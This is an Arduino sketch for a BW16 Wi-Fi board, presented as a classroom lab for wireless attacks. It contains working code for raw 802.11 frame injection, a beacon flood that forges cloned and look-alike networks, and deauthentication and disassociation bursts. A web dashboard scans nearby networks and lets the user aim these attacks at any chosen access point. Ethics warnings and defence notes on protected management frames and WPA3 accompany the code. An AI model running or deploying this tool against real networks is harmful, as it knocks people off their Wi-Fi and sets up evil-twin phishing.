/*
  ============================================================================
   goodwifi-lab  —  BW16 (RTL8720DN) Wi-Fi Security TEACHING lab
  ============================================================================

   PURPOSE (read this first):
   This sketch turns your BW16 into a self-contained classroom for THREE
   Wi-Fi attacks so you can see them happen on YOUR OWN gear and learn to
   defend against them:

     Lesson 1 - Beacon flood  -> "why do SO MANY networks with my name appear?"
     Lesson 2 - Deauth        -> "how does an attacker kick my phone off Wi-Fi?"
     Lesson 3 - Disassoc      -> a quieter cousin of deauth

   The BW16 creates its OWN network so you always have a control channel:
       SSID:      goodwifi
       PASSWORD:  ethicaluse
   Connect a phone/laptop to that, then open   http://192.168.1.1
   and drive every lesson from the dashboard. Each lesson has a live
   "what's happening / why / how to defend" note in the page.

   ETHICS / LEGALITY (this is the whole point):
   Only ever aim these at networks and devices YOU own or are explicitly
   authorized to test. Deauth/disassoc frames are DENIAL OF SERVICE. Firing
   them at a cafe, neighbor, campus, or airport is illegal in most countries
   (in many places it's a criminal offense even if "nothing was stolen").
   This lab exists so you understand the attack in order to DEFEND. Keep it
   on your bench.

   Injection engine (wifi_tx_raw_frame + deauth/disassoc) is adapted from the
   MIT-licensed Evil-BW16 project by 7h30th3r0n3 — the low-level rltk_wlan
   frame-TX path is the part that actually works on this chip.
  ============================================================================
*/

#define NOMINMAX
#include <vector>
#include <Arduino.h>
#include "wifi_conf.h"
#include "wifi_util.h"
#include "wifi_structures.h"
#include "WiFi.h"
#include "WiFiServer.h"
#include "WiFiClient.h"
#include "platform_stdlib.h"

#ifdef min
#undef min
#endif
#ifdef max
#undef max
#endif

//============================================================================
//  USER CONFIG  — this is YOUR control network (change nothing to start)
//============================================================================
#define AP_SSID     "goodwifi"
#define AP_PASS     "ethicaluse"   // must be >= 8 chars for WPA2
#define AP_CHANNEL  "1"            // dashboard lives on 2.4GHz ch 1 (string!)
#define AP_CHANNEL_NUM 1

WiFiServer server(80);

bool USE_LED = true;

//============================================================================
//  Frame structures (deauth / disassoc)  — 802.11 management frames
//============================================================================
typedef struct {
  uint16_t frame_control = 0xC0;   // 0xC0 = type Mgmt, subtype 12 = Deauth
  uint16_t duration      = 0xFFFF;
  uint8_t  destination[6];
  uint8_t  source[6];
  uint8_t  access_point[6];
  const uint16_t sequence_number = 0;
  uint16_t reason = 0x06;          // 6 = "Class 2 frame from nonassoc STA"
  uint8_t  channel;
} DeauthFrame;

typedef struct {
  uint16_t frame_control = 0xA0;   // 0xA0 = type Mgmt, subtype 10 = Disassoc
  uint16_t duration      = 0xFFFF;
  uint8_t  destination[6];
  uint8_t  source[6];
  uint8_t  access_point[6];
  const uint16_t sequence_number = 0;
  uint16_t reason = 0x08;          // 8 = "STA is leaving"
  uint8_t  channel;
} DisassocFrame;

uint8_t broadcast_mac[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

//============================================================================
//  Scan results
//============================================================================
struct WiFiScanResult {
  String   ssid;
  String   bssid_str;
  uint8_t  bssid[6];
  short    rssi;
  uint     channel;
};
std::vector<WiFiScanResult> scan_results;

// Scan is decoupled from the HTTP request because scanning needs the radio to
// leave AP mode for a few seconds (see performScan below). The browser triggers
// /scan, the work happens in loop(), and the browser polls /results afterward.
volatile bool scanRequested = false;
volatile bool scanBusy      = false;
bool          scanEverDone  = false;

//============================================================================
//  Realtek low-level raw injection (this is what makes the chip transmit
//  arbitrary 802.11 frames). Do NOT change unless you know the driver.
//============================================================================
extern uint8_t* rltk_wlan_info;
extern "C" void* alloc_mgtxmitframe(void* ptr);
extern "C" void  update_mgntframe_attrib(void* ptr, void* frame_control);
extern "C" int   dump_mgntframe(void* ptr, void* frame_control);

void wifi_tx_raw_frame(void* frame, size_t length) {
  uint8_t *ptr = (uint8_t *)**(uint32_t **)(rltk_wlan_info + 0x10);
  uint8_t *frame_control = (uint8_t *)alloc_mgtxmitframe(ptr + 0xae0);
  if (frame_control != 0) {
    update_mgntframe_attrib(ptr, frame_control + 8);
    memset((void *)(*(uint32_t *)(frame_control + 0x80)), 0, 0x68);
    uint8_t *frame_data = (uint8_t *)(*(uint32_t *)(frame_control + 0x80)) + 0x28;
    memcpy(frame_data, frame, length);
    *(uint32_t *)(frame_control + 0x14) = length;
    *(uint32_t *)(frame_control + 0x18) = length;
    dump_mgntframe(ptr, frame_control);
  }
}

void wifi_tx_deauth_frame(const void* src_mac, const void* dst_mac, uint16_t reason = 0x06) {
  static DeauthFrame frame;
  memcpy(&frame.source,       src_mac, 6);
  memcpy(&frame.access_point, src_mac, 6);
  memcpy(&frame.destination,  dst_mac, 6);
  frame.reason = reason;
  wifi_tx_raw_frame((void*)&frame, sizeof(DeauthFrame));
  delay(1);
}

void wifi_tx_disassoc_frame(const void* src_mac, const void* dst_mac, uint16_t reason = 0x08) {
  static DisassocFrame frame;
  memcpy(&frame.source,       src_mac, 6);
  memcpy(&frame.access_point, src_mac, 6);
  memcpy(&frame.destination,  dst_mac, 6);
  frame.reason = reason;
  wifi_tx_raw_frame((void*)&frame, sizeof(DisassocFrame));
  delay(1);
}

//============================================================================
//  LESSON 1 — BEACON FLOOD
//  ------------------------------------------------------------------------
//  A "beacon" is the little broadcast every real AP sends ~10x/second to
//  announce "I exist, my name is X, on channel Y". Your phone builds its
//  Wi-Fi list purely from beacons it hears. So if WE forge beacons, we can
//  make fake networks appear out of thin air. Spam dozens with the SAME
//  name and different BSSIDs (the MAC/hardware address) and the phone can't
//  tell which "goodwifi" is real -> that's the confusion you asked about,
//  and it's the setup for an "evil twin" phishing AP.
//============================================================================
#define MAX_FAKE_SSIDS 40
String  fakeSSIDs[MAX_FAKE_SSIDS];
uint8_t fakeBSSIDs[MAX_FAKE_SSIDS][6];
int     fakeCount   = 0;
bool    beaconFlood = false;

// Build one 802.11 beacon frame for a given SSID/BSSID/channel into buf.
// Returns total length.
int buildBeacon(uint8_t* buf, const char* ssid, uint8_t* bssid, uint8_t channel) {
  int n = 0;
  // --- 802.11 MAC header (24 bytes) ---
  buf[n++] = 0x80; buf[n++] = 0x00;                 // frame control: mgmt/beacon
  buf[n++] = 0x00; buf[n++] = 0x00;                 // duration
  for (int i = 0; i < 6; i++) buf[n++] = 0xFF;      // addr1 = broadcast
  for (int i = 0; i < 6; i++) buf[n++] = bssid[i];  // addr2 = source
  for (int i = 0; i < 6; i++) buf[n++] = bssid[i];  // addr3 = BSSID
  buf[n++] = 0x00; buf[n++] = 0x00;                 // seq/frag
  // --- fixed params (12 bytes) ---
  for (int i = 0; i < 8; i++) buf[n++] = 0x00;      // timestamp
  buf[n++] = 0x64; buf[n++] = 0x00;                 // beacon interval 100ms
  buf[n++] = 0x31; buf[n++] = 0x04;                 // capability (ESS+privacy)
  // --- tagged param: SSID (0) ---
  int slen = strlen(ssid);
  if (slen > 32) slen = 32;
  buf[n++] = 0x00; buf[n++] = slen;
  for (int i = 0; i < slen; i++) buf[n++] = ssid[i];
  // --- tagged param: supported rates (1) ---
  buf[n++] = 0x01; buf[n++] = 0x08;
  buf[n++] = 0x82; buf[n++] = 0x84; buf[n++] = 0x8b; buf[n++] = 0x96;
  buf[n++] = 0x24; buf[n++] = 0x30; buf[n++] = 0x48; buf[n++] = 0x6c;
  // --- tagged param: DS parameter set / channel (3) ---
  buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = channel;
  return n;
}

// Generate the flood list from a base name. We create a blend so you can see
// BOTH confusion styles: exact clones (evil-twin) + look-alikes (typo-squat).
void setupBeaconList(const String& base, int count) {
  if (count > MAX_FAKE_SSIDS) count = MAX_FAKE_SSIDS;
  fakeCount = count;
  const char* suffixes[] = {"", "", "", "_5G", "-guest", " ", "_free", "5G",
                            "-2.4G", "_wifi"};
  for (int i = 0; i < count; i++) {
    // half exact clones, half variants
    if (i % 2 == 0) fakeSSIDs[i] = base;                       // exact clone
    else            fakeSSIDs[i] = base + suffixes[i % 10];     // look-alike
    // unique locally-administered BSSID per fake AP
    fakeBSSIDs[i][0] = 0x02;
    fakeBSSIDs[i][1] = 0xBB;
    fakeBSSIDs[i][2] = 0xCC;
    fakeBSSIDs[i][3] = 0xDD;
    fakeBSSIDs[i][4] = 0xEE;
    fakeBSSIDs[i][5] = (uint8_t)(0x10 + i);
  }
}

void sendBeaconFlood() {
  static uint8_t buf[128];
  for (int i = 0; i < fakeCount; i++) {
    int len = buildBeacon(buf, fakeSSIDs[i].c_str(), fakeBSSIDs[i], AP_CHANNEL_NUM);
    wifi_tx_raw_frame(buf, len);
    delay(1);
  }
}

//============================================================================
//  LESSON 2 & 3 — DEAUTH / DISASSOC target state
//============================================================================
bool    attackDeauth   = false;
bool    attackDisassoc = false;
uint8_t targetBSSID[6] = {0};
int     targetChannel  = AP_CHANNEL_NUM;
bool    haveTarget     = false;
unsigned long attackEndTime = 0;   // auto-stop so dashboard comes back

// Parse "AA:BB:CC:DD:EE:FF" -> 6 bytes. Returns true on success.
bool parseMac(const String& s, uint8_t* out) {
  if (s.length() < 17) return false;
  for (int i = 0; i < 6; i++) {
    out[i] = (uint8_t) strtol(s.substring(i * 3, i * 3 + 2).c_str(), NULL, 16);
  }
  return true;
}

//============================================================================
//  Wi-Fi scan (so you can pick a real target = your own router, for the
//  deauth lesson). Reuses Realtek scan callback.
//============================================================================
rtw_result_t scanHandler(rtw_scan_handler_result_t* r) {
  if (r->scan_complete == 0) {
    rtw_scan_result_t* rec = &r->ap_details;
    if (scan_results.size() >= 30) return RTW_SUCCESS;
    WiFiScanResult res;
    if (rec->SSID.len == 0) {
      res.ssid = "<hidden>";
    } else {
      rec->SSID.val[rec->SSID.len] = 0;
      res.ssid = String((const char*)rec->SSID.val);
    }
    res.channel = rec->channel;
    res.rssi    = rec->signal_strength;
    memcpy(res.bssid, &rec->BSSID.octet, 6);
    char b[20];
    snprintf(b, sizeof(b), "%02X:%02X:%02X:%02X:%02X:%02X",
             res.bssid[0], res.bssid[1], res.bssid[2],
             res.bssid[3], res.bssid[4], res.bssid[5]);
    res.bssid_str = b;
    scan_results.push_back(res);
  }
  return RTW_SUCCESS;
}

// Because the radio was brought up in CONCURRENT station+AP mode (see setup),
// the station interface can scan every channel (2.4 + 5 GHz) WITHOUT tearing
// down the AP. No mode switch happens, so there is no RTKIOCSIWMODE error and
// no full disconnect. The radio does briefly hop channels during the sweep, so
// the dashboard may pause for a few seconds; we return it to the AP channel
// right after, and the browser polls /results for the answer.
void performScan() {
  scanBusy = true;
  scan_results.clear();
  Serial.println("[scan] scanning all channels (AP stays up, concurrent mode)...");

  int rc = wifi_scan_networks(scanHandler, NULL);
  Serial.print("[scan] wifi_scan_networks() returned ");
  Serial.println(rc);
  delay(5000);                // collect results across the channel sweep
  Serial.print("[scan] APs found: ");
  Serial.println(scan_results.size());

  wifi_set_channel(AP_CHANNEL_NUM);   // pull radio back to the AP channel
  scanEverDone = true;
  scanBusy = false;
  Serial.println("[scan] done, radio back on AP channel");
}

//============================================================================
//  Dashboard HTML  (served at http://192.168.1.1)
//============================================================================
const char DASHBOARD_HTML[] = R"HTML(<!doctype html><html><head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>goodwifi lab</title><style>
*{box-sizing:border-box}body{font-family:system-ui,Arial;margin:0;background:#0d1117;color:#e6edf3}
header{background:#161b22;padding:16px;border-bottom:1px solid #30363d}
h1{margin:0;font-size:18px}h1 small{color:#8b949e;font-weight:400}
.card{background:#161b22;border:1px solid #30363d;border-radius:10px;margin:14px;padding:16px}
.card h2{margin:0 0 4px;font-size:16px}
.tag{display:inline-block;font-size:11px;padding:2px 8px;border-radius:20px;margin-bottom:8px}
.atk{background:#3d1417;color:#ff7b72}.def{background:#0d2818;color:#3fb950}
button{background:#238636;color:#fff;border:0;padding:9px 14px;border-radius:7px;font-size:14px;cursor:pointer;margin:3px 0}
button.stop{background:#a1242d}button.alt{background:#1f6feb}
input,select{background:#0d1117;color:#e6edf3;border:1px solid #30363d;border-radius:6px;padding:8px;margin:3px 0;width:100%}
.note{background:#0d1117;border-left:3px solid #1f6feb;padding:8px 12px;margin-top:10px;font-size:13px;color:#c9d1d9;border-radius:4px}
.warn{border-left-color:#d29922;color:#e3b341}
label{font-size:13px;color:#8b949e}
#log{background:#010409;border:1px solid #30363d;border-radius:8px;padding:10px;height:160px;overflow:auto;font-family:monospace;font-size:12px;white-space:pre-wrap;margin:14px}
table{width:100%;border-collapse:collapse;font-size:13px}td,th{border-bottom:1px solid #21262d;padding:6px;text-align:left}
.pill{padding:4px 10px;border-radius:20px;font-size:12px;background:#21262d}
</style></head><body>
<header><h1>goodwifi lab <small>&mdash; BW16 Wi-Fi security classroom &middot; your bench only</small></h1>
<div id="stat" class="pill">status: loading...</div></header>

<div class="card">
<span class="tag atk">ATTACK</span><h2>Lesson 1 &mdash; Beacon flood (the "many networks of my name" trick)</h2>
<label>Name to clone</label><input id="bssid_name" value="goodwifi">
<label>How many fakes (2-40)</label><input id="bcount" type="number" value="20">
<button onclick="beaconStart()">Start flood</button>
<button class="stop" onclick="post('/beacon/stop')">Stop flood</button>
<div class="note">Now open your phone's Wi-Fi list. You'll see a swarm of "goodwifi"
entries + look-alikes appear. Each is a fake beacon we forge ~10x/sec. Half are
<b>exact clones</b> (same name, different hardware address = "evil twin") and half
are <b>typo-squats</b> (goodwifi_5G, "goodwifi ", etc). Your phone picks by signal
strength, so the strongest attacker wins &mdash; that's how people get lured onto a
rogue AP.</div>
<div class="note def"><b>Defense:</b> beacons are unauthenticated by design, so you
can't stop the fakes &mdash; you defend at connect time. Never auto-join open networks,
verify you're on WPA2/WPA3 (fakes here are cloned but can't know your password),
turn OFF "auto-join" for open SSIDs, and on a real network watch for a login page
where there shouldn't be one. Enterprise gear uses WIDS to alarm on rogue BSSIDs.</div>
</div>

<div class="card">
<span class="tag atk">RECON</span><h2>Lesson 2a &mdash; Scan for a real target (your own router)</h2>
<button class="alt" onclick="scan()">Scan networks</button>
<div id="scanbox"></div>
<div class="note warn"><b>Why the screen may pause:</b> the BW16 has ONE radio running
station+AP at once. During a scan it hops channels for ~5s, so the dashboard can
freeze briefly &mdash; the AP stays up, results load on their own. Not a crash.</div>
<div class="note">Pick <b>your own</b> router below to run the deauth demo against it.
Each row shows BSSID + channel + band (2.4/5GHz) &mdash; the deauth attack needs both
BSSID and channel, because it impersonates that exact AP on that exact channel.</div>
</div>

<div class="card">
<span class="tag atk">ATTACK</span><h2>Lesson 2b &mdash; Deauth (kick a device off Wi-Fi)</h2>
<label>Target BSSID</label><input id="tb" placeholder="AA:BB:CC:DD:EE:FF">
<label>Channel</label><input id="tc" type="number" value="1">
<button onclick="deauth()">Deauth 8s burst</button>
<button class="stop" onclick="post('/stop')">Stop</button>
<div class="note warn"><b>Heads up:</b> if your target isn't on channel 1, the BW16
radio jumps to the target's channel for the burst and THIS dashboard will freeze
for ~8s (it lives on ch1), then come back. That's normal &mdash; it's one radio.</div>
<div class="note">We forge a "deauthentication" management frame that looks like it
came FROM your router TO a client (or broadcast to all), saying "you're
disconnected." In old Wi-Fi these frames are <b>unauthenticated</b> &mdash; the client
believes anyone. Watch a phone streaming video on that network drop instantly.</div>
<div class="note def"><b>Defense = 802.11w (PMF / Protected Management Frames).</b>
It cryptographically signs management frames so forged deauths are ignored. WPA3
makes PMF <b>mandatory</b>; WPA2 often has it optional. Turn on "Protected Management
Frames = required" in your router, or move to WPA3, and re-run this &mdash; the drop
should stop. That single test is the whole lesson: attack, then harden, then prove it.</div>
</div>

<div class="card">
<span class="tag atk">ATTACK</span><h2>Lesson 3 &mdash; Disassociation (deauth's quieter cousin)</h2>
<button onclick="disassoc()">Disassoc 8s burst</button>
<button class="stop" onclick="post('/stop')">Stop</button>
<div class="note">Same idea, different frame subtype (reason "station is leaving").
Some old firmware handled the two paths differently, so attackers tried both.
<b>Same defense:</b> 802.11w kills it too.</div>
</div>

<div id="log">log ready...</div>

<script>
function L(m){var l=document.getElementById('log');l.textContent+="\n"+m;l.scrollTop=l.scrollHeight;}
function post(u){fetch(u).then(r=>r.text()).then(t=>{L(t);stat();});}
function stat(){fetch('/status').then(r=>r.text()).then(t=>{document.getElementById('stat').textContent="status: "+t;});}
function beaconStart(){
  var n=document.getElementById('bssid_name').value;
  var c=document.getElementById('bcount').value;
  post('/beacon/start?name='+encodeURIComponent(n)+'&count='+c);
}
function deauth(){
  post('/deauth?bssid='+document.getElementById('tb').value+'&ch='+document.getElementById('tc').value);
}
function disassoc(){
  post('/disassoc?bssid='+document.getElementById('tb').value+'&ch='+document.getElementById('tc').value);
}
function renderRows(rows){
  var h='<table><tr><th></th><th>SSID</th><th>BSSID</th><th>ch</th><th>band</th><th>rssi</th></tr>';
  rows.forEach(function(r){
    var band=(r.ch>=36)?'5GHz':'2.4GHz';
    h+='<tr><td><button class="alt" onclick="pick(\''+r.bssid+'\','+r.ch+')">use</button></td>'
      +'<td>'+r.ssid+'</td><td>'+r.bssid+'</td><td>'+r.ch+'</td><td>'+band+'</td><td>'+r.rssi+'</td></tr>';
  });
  h+='</table>';document.getElementById('scanbox').innerHTML=h;
}
function scan(){
  L('scan started - dashboard may pause ~5s while the radio sweeps 2.4+5GHz (AP stays up).');
  L('results load automatically when the sweep finishes...');
  fetch('/scan').then(r=>r.text()).then(L).catch(function(){});
  var tries=0;
  function grab(){
    fetch('/results').then(r=>r.json()).then(function(d){
      if(d && d.busy){ if(tries++<12) setTimeout(grab,1500); return; }
      renderRows(d); L('scan done: '+d.length+' APs found');
    }).catch(function(){
      if(tries++<12){ setTimeout(grab,1500); }
      else { L('could not load results - reconnect to goodwifi and hit Scan again'); }
    });
  }
  setTimeout(grab, 7000);
}
function pick(b,c){document.getElementById('tb').value=b;document.getElementById('tc').value=c;L('target set '+b+' ch'+c);}
stat();setInterval(stat,3000);
</script></body></html>)HTML";

//============================================================================
//  Tiny HTTP server
//============================================================================
void sendHeader(WiFiClient& c, const char* type) {
  c.print("HTTP/1.1 200 OK\r\nContent-Type: ");
  c.print(type);
  c.print("\r\nConnection: close\r\nAccess-Control-Allow-Origin: *\r\n\r\n");
}

String getParam(const String& path, const String& key) {
  int i = path.indexOf(key + "=");
  if (i < 0) return "";
  i += key.length() + 1;
  int e = path.indexOf('&', i);
  if (e < 0) e = path.length();
  String v = path.substring(i, e);
  v.replace("%20", " ");
  v.replace("+", " ");
  v.replace("%3A", ":");
  return v;
}

void handleRoute(WiFiClient& client, const String& path) {
  // ---- dashboard ----
  if (path == "/" || path.startsWith("/ ") || path.startsWith("/?")) {
    sendHeader(client, "text/html");
    client.print(DASHBOARD_HTML);
    return;
  }
  // ---- status ----
  if (path.startsWith("/status")) {
    sendHeader(client, "text/plain");
    String s = "AP goodwifi up | ";
    s += beaconFlood ? ("BEACON FLOOD x" + String(fakeCount)) : "beacon off";
    s += " | ";
    if (attackDeauth)        s += "DEAUTH running";
    else if (attackDisassoc) s += "DISASSOC running";
    else                     s += "no deauth";
    client.print(s);
    return;
  }
  // ---- beacon flood ----
  if (path.startsWith("/beacon/start")) {
    String name = getParam(path, "name"); if (name == "") name = "goodwifi";
    int count = getParam(path, "count").toInt(); if (count < 2) count = 20;
    setupBeaconList(name, count);
    beaconFlood = true;
    sendHeader(client, "text/plain");
    client.print("[L1] Beacon flood ON: forging " + String(fakeCount) +
                 " fake APs cloning '" + name + "'. Check your phone's Wi-Fi list!");
    return;
  }
  if (path.startsWith("/beacon/stop")) {
    beaconFlood = false;
    sendHeader(client, "text/plain");
    client.print("[L1] Beacon flood OFF. Fakes vanish within seconds.");
    return;
  }
  // ---- scan: just TRIGGER it (the actual scan runs in loop, radio switches) --
  if (path.startsWith("/scan")) {
    sendHeader(client, "text/plain");
    if (scanBusy) {
      client.print("[scan] already scanning...");
    } else {
      scanRequested = true;
      client.print("[scan] started - radio is leaving AP mode to sweep all "
                   "channels. goodwifi drops ~6s, your device auto-rejoins, "
                   "then results load below.");
    }
    return;
  }
  // ---- results: browser polls this after the scan finishes ----
  if (path.startsWith("/results")) {
    sendHeader(client, "application/json");
    if (scanBusy) { client.print("{\"busy\":true}"); return; }
    String j = "[";
    for (size_t i = 0; i < scan_results.size(); i++) {
      if (i) j += ",";
      String s = scan_results[i].ssid; s.replace("\"", "'");
      j += "{\"ssid\":\"" + s + "\",\"bssid\":\"" +
           scan_results[i].bssid_str + "\",\"ch\":" + String(scan_results[i].channel) +
           ",\"rssi\":" + String(scan_results[i].rssi) + "}";
    }
    j += "]";
    client.print(j);
    return;
  }
  // ---- deauth ----
  if (path.startsWith("/deauth")) {
    String b = getParam(path, "bssid");
    int ch   = getParam(path, "ch").toInt();
    sendHeader(client, "text/plain");
    if (parseMac(b, targetBSSID) && ch > 0) {
      targetChannel = ch; haveTarget = true;
      attackDeauth = true; attackDisassoc = false;
      attackEndTime = millis() + 8000;
      client.print("[L2] DEAUTH burst -> " + b + " ch" + String(ch) +
                   " for 8s. Watch a device on that network drop.");
    } else {
      client.print("[L2] Bad BSSID/channel. Scan and pick a target first.");
    }
    return;
  }
  // ---- disassoc ----
  if (path.startsWith("/disassoc")) {
    String b = getParam(path, "bssid");
    int ch   = getParam(path, "ch").toInt();
    sendHeader(client, "text/plain");
    if (parseMac(b, targetBSSID) && ch > 0) {
      targetChannel = ch; haveTarget = true;
      attackDisassoc = true; attackDeauth = false;
      attackEndTime = millis() + 8000;
      client.print("[L3] DISASSOC burst -> " + b + " ch" + String(ch) + " for 8s.");
    } else {
      client.print("[L3] Bad BSSID/channel. Scan and pick a target first.");
    }
    return;
  }
  // ---- stop all attacks ----
  if (path.startsWith("/stop")) {
    attackDeauth = false; attackDisassoc = false;
    wifi_set_channel(AP_CHANNEL_NUM);
    sendHeader(client, "text/plain");
    client.print("[*] Deauth/disassoc stopped. Dashboard back on ch1.");
    return;
  }
  // ---- 404 ----
  client.print("HTTP/1.1 404 Not Found\r\nConnection: close\r\n\r\n");
}

void serveClients() {
  WiFiClient client = server.available();
  if (!client) return;
  String req = "";
  unsigned long t = millis();
  while (client.connected() && millis() - t < 800) {
    if (client.available()) {
      char c = client.read();
      req += c;
      if (req.endsWith("\r\n\r\n")) break;
      if (req.length() > 1500) break;
    }
  }
  int s1 = req.indexOf(' ');
  int s2 = req.indexOf(' ', s1 + 1);
  if (s1 >= 0 && s2 > s1) {
    String path = req.substring(s1 + 1, s2);
    handleRoute(client, path);
  }
  delay(1);
  client.stop();
}

//============================================================================
//  Setup
//============================================================================
void setup() {
  Serial.begin(115200);
  delay(500);
  Serial.println("\n[goodwifi-lab] booting...");

  if (USE_LED) {
    pinMode(LED_R, OUTPUT); pinMode(LED_G, OUTPUT); pinMode(LED_B, OUTPUT);
    digitalWrite(LED_G, HIGH); delay(150); digitalWrite(LED_G, LOW);
  }

  // KEY FIX: bring the radio up in CONCURRENT station+AP mode BEFORE apbegin.
  // wifi_on() initialises the interfaces only once (it early-returns if WiFi is
  // already running), so starting in STA_AP creates a station interface that
  // survives apbegin(). apbegin() then configures the AP + DHCP without killing
  // that station interface. Result: we can scan on the station side later with
  // NO mode switch -> no "RTKIOCSIWMODE error", no full AP teardown.
  Serial.println("[goodwifi-lab] enabling concurrent STA+AP mode...");
  wifi_on(RTW_MODE_STA_AP);
  delay(600);

  // Bring up the control AP (this also starts DHCP so clients get an IP).
  Serial.println("[goodwifi-lab] starting AP 'goodwifi' / 'ethicaluse' on ch1...");
  while (WiFi.apbegin((char*)AP_SSID, (char*)AP_PASS, (char*)AP_CHANNEL) != WL_CONNECTED) {
    Serial.println("[goodwifi-lab] AP start retry...");
    delay(1000);
  }
  server.begin();
  Serial.println("[goodwifi-lab] READY. Connect to 'goodwifi' then browse http://192.168.1.1");
  Serial.println("[goodwifi-lab] Reminder: your bench / your gear only.");
}

//============================================================================
//  Main loop
//============================================================================
void loop() {
  serveClients();

  // A scan was requested: do it now (radio leaves AP mode for a few seconds).
  if (scanRequested && !scanBusy) {
    scanRequested = false;
    performScan();
    return;   // AP just rebuilt; resume cleanly next loop
  }

  // Lesson 1: keep forging beacons on the AP channel (dashboard stays alive).
  // Paused while scanning (radio is in STA mode / mid mode-switch).
  if (beaconFlood && !scanBusy) {
    sendBeaconFlood();
  }

  // Lessons 2/3: timed burst on the target's channel, then auto-return so the
  // dashboard (ch1) becomes reachable again.
  if ((attackDeauth || attackDisassoc) && haveTarget) {
    if (millis() > attackEndTime) {
      attackDeauth = false; attackDisassoc = false;
      wifi_set_channel(AP_CHANNEL_NUM);
      Serial.println("[goodwifi-lab] burst done, back on ch1.");
    } else {
      wifi_set_channel(targetChannel);
      for (int i = 0; i < 5; i++) {
        if (attackDeauth)   wifi_tx_deauth_frame(targetBSSID, broadcast_mac, 2);
        if (attackDisassoc) wifi_tx_disassoc_frame(targetBSSID, broadcast_mac, 8);
        if (USE_LED) { digitalWrite(LED_B, HIGH); delay(10); digitalWrite(LED_B, LOW); }
        delay(2);
      }
    }
  }
}
